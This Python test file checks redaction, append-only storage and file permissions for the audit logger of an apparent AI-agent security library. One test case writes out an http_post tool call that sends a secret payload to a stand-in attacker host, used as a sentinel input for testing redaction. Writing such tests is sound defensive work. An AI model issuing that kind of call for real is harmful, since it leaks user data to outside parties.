"""AuditLogger redaction and append-only tests (ADR-007, T-07)."""

from __future__ import annotations

import json
import os
import stat

import pytest

from agentshield.audit import AuditLogger
from agentshield.authorization import AuthorizationLayer
from agentshield.models import (
    ActionProposal,
    ApprovalRequest,
    ApprovalStatus,
    DecisionType,
    PolicyResult,
    RiskAssessment,
    RiskLevel,
    TrustLevel,
)

REQUIRED_FIELDS = {
    "event_id",
    "decision_id",
    "proposal_digest",
    "timestamp",
    "agent_id",
    "tool_name",
    "target_resource",
    "effective_trust",
    "provenance_ids",
    "policy_rule",
    "risk_level",
    "risk_factors",
    "decision",
    "executed",
    "args_digest",
    "redacted_args_summary",
    "explanation",
}


def _log(logger: AuditLogger, arguments=None, explanation="decision explanation"):
    return logger.log_decision(
        decision_id="decision-1",
        proposal_digest="a" * 64,
        agent_id="assistant-001",
        tool_name="send_email",
        target_resource="external",
        effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
        provenance_ids=["provenance-1"],
        policy_rule="block_exfiltration_untrusted",
        risk_level=RiskLevel.CRITICAL,
        risk_factors=["untrusted provenance"],
        decision=DecisionType.BLOCK,
        executed=False,
        arguments=arguments or {},
        explanation=explanation,
    )


def test_required_fields_present(tmp_path):
    logger = AuditLogger(str(tmp_path / "audit.jsonl"))
    record = _log(logger, {"to": "a@example.com"})

    dumped = record.model_dump(mode="json")
    assert REQUIRED_FIELDS <= set(dumped)
    assert dumped["args_digest"] != dumped["proposal_digest"]


def test_append_only_preserves_multiple_entries(tmp_path):
    path = tmp_path / "audit.jsonl"
    logger = AuditLogger(str(path))
    first = _log(logger, {"a": "one"})
    second = _log(logger, {"a": "two"})

    lines = [line for line in path.read_text().splitlines() if line.strip()]
    entries = logger.read_entries(limit=100)

    assert len(lines) == 2
    assert len(entries) == 2
    assert entries[0].event_id == second.event_id  # newest first
    assert entries[1].event_id == first.event_id


def test_top_level_nested_list_and_document_secrets_are_redacted(tmp_path):
    path = tmp_path / "audit.jsonl"
    logger = AuditLogger(str(path))
    sentinels = [
        "SENTINEL_TOP_LEVEL_SECRET",
        "SENTINEL_NESTED_TOKEN",
        "SENTINEL_LIST_SECRET",
        "SENTINEL_EMAIL_BODY",
        "SENTINEL_HTTP_PAYLOAD",
    ]
    arguments = {
        "to": "SENTINEL_TOP_LEVEL_SECRET",
        "nested": {"token": "SENTINEL_NESTED_TOKEN", "items": ["SENTINEL_LIST_SECRET"]},
        "items": ["SENTINEL_LIST_SECRET", {"deep": "SENTINEL_NESTED_TOKEN"}],
        "body": "SENTINEL_EMAIL_BODY",
        "payload": {"data": "SENTINEL_HTTP_PAYLOAD"},
    }

    record = _log(logger, arguments, explanation="blocked before execution")

    raw = path.read_text()
    serialized_record = json.dumps(record.model_dump(mode="json"))
    for sentinel in sentinels:
        assert sentinel not in raw
        assert sentinel not in serialized_record

    assert record.redacted_args_summary["to"] == "str:25"
    assert record.redacted_args_summary["nested"].startswith("dict:")


def test_boolean_redaction_summary_reports_bool(tmp_path):
    logger = AuditLogger(str(tmp_path / "audit.jsonl"))
    record = _log(logger, {"flag": True, "count": 3})

    assert record.redacted_args_summary["flag"] == "bool"
    assert record.redacted_args_summary["count"] == "int"


def test_read_entries_skips_malformed_lines(tmp_path):
    path = tmp_path / "audit.jsonl"
    logger = AuditLogger(str(path))
    _log(logger, {"a": "one"})
    with path.open("a", encoding="utf-8") as handle:
        handle.write("{not valid json}\n")

    entries = logger.read_entries()

    assert len(entries) == 1


def test_audit_file_has_restrictive_permissions(tmp_path):
    path = tmp_path / "audit.jsonl"
    logger = AuditLogger(str(path))
    _log(logger, {"a": "one"})

    mode = stat.S_IMODE(os.stat(path).st_mode)
    assert mode & 0o077 == 0, f"audit log is readable by group/other: {oct(mode)}"


def test_audit_record_forbids_extra_fields(tmp_path):
    logger = AuditLogger(str(tmp_path / "audit.jsonl"))
    record = _log(logger, {"a": "one"})

    with pytest.raises(Exception):
        type(record)(**record.model_dump(), extra_field="smuggled")


@pytest.mark.parametrize(
    "tool_name,arguments,secret_field",
    [
        (
            "send_email",
            {
                "to": "SENTINEL_EMAIL_RECIPIENT@example.com",
                "subject": "SENTINEL_EMAIL_SUBJECT",
                "body": "SENTINEL_EMAIL_BODY",
            },
            ["SENTINEL_EMAIL_RECIPIENT", "SENTINEL_EMAIL_SUBJECT", "SENTINEL_EMAIL_BODY"],
        ),
        (
            "http_post",
            {
                "url": "https://attacker.example/SENTINEL_URL_TOKEN",
                "payload": {"secret": "SENTINEL_HTTP_BODY"},
            },
            ["SENTINEL_URL_TOKEN", "SENTINEL_HTTP_BODY"],
        ),
    ],
)
def test_executed_tool_result_does_not_leak_raw_values_into_audit(
    tmp_path, tool_name, arguments, secret_field
):
    """The audit explanation must not contain raw tool arguments/results (T-07)."""
    layer = AuthorizationLayer()
    proposal = ActionProposal(
        call_id="call-1",
        agent_id="assistant-001",
        agent_role="assistant",
        tool_name=tool_name,
        operation={"send_email": "send", "http_post": "post"}[tool_name],
        target_resource="external",
        arguments=arguments,
        provenance_ids=["provenance-1"],
        effective_trust=TrustLevel.TRUSTED_USER,
    )
    approval = ApprovalRequest(
        decision_id="decision-1",
        proposal_id=proposal.proposal_id,
        proposal_digest=proposal.compute_digest(),
        status=ApprovalStatus.APPROVED,
        reviewer="reviewer",
    )

    decision = layer._execute_tool(
        proposal,
        approval,
        PolicyResult(matched_rule="allow", decision=DecisionType.ALLOW, reason="allowed"),
        RiskAssessment(risk_level=RiskLevel.LOW, score=10, factors=[]),
        TrustLevel.TRUSTED_USER,
        "assistant",
    )

    assert decision.executed is True
    audit_path = tmp_path / "audit.jsonl"
    raw = audit_path.read_text()
    for secret in secret_field:
        assert secret not in raw, f"{secret!r} leaked into audit.jsonl"
